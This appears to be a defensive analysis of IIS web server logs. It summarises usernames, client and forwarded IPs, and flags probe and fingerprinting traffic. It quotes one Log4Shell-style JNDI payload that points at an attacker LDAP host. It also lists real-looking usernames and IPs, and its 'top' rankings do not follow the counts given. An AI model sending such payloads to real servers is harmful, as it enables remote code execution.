# PRD-02 Log Analysis: User IP Summary

Scope: `/mnt/r/W3SVC1/u*.log`

## Summary

`prd-02` is a compact IIS log set that overlaps the late-June window of `prd-01`, but it is not just a duplicate copy. The early files are mostly internal and application traffic, while the later `_x` files include the strongest crawler and bot activity in this environment.

## Key Findings

- Total rows scanned: `7,526`
- Top usernames:
  - `egrodriguez` - `17`
  - `cmtetreault` - `192`
  - `rmleonard` - `91`
  - `nrichards` - `39`
  - `lnabujaradeh` - `214`
- Top client IPs:
  - `10.109.9.74` - `3,690`
  - `10.109.9.162` - `2,852`
  - `10.109.8.188` - `20`
  - `134.71.250.125` - `16`
  - `10.109.19.237` - `907`
- Top forwarded/public-side IPs:
  - `76.174.214.81` - `216`
  - `43.162.217.163` - `173`
  - `81.70.175.178` - `170`
  - `52.189.70.103` - `168`
  - `20.72.225.13` - `167`

## Interpretation

- `10.109.8.188`, `10.109.9.74`, and `10.109.9.162` behave like the normal internal or edge-side activity in this environment.
- `134.71.250.125` and `10.109.19.237` are the main suspicious sources.
- The `_x` files are much more useful for attribution because they include the forwarded client IP column.

## Notable Pages

- `/`
- `/assigntime`
- `/senate/attachments.aspx`
- `/senate/ScriptResource.axd`
- `/senate/docs/AP026190ref_1.pdf`
- `/curriculum-development/ECOsV3/defaultv3.aspx`

## Suspicious Activity

- `134.71.250.125`
  - `2026-06-17`
  - `Rapid7/JBoss` version-check style requests
- `10.109.19.237`
  - `2026-06-19`
  - repeated probe-style requests with `MSIE` and `Sun Web Console Fingerprinter` user agents
  - includes `${jndi:ldap://10.109.19.237:13456}` payloads

That activity should be treated as security-relevant, not normal user traffic.
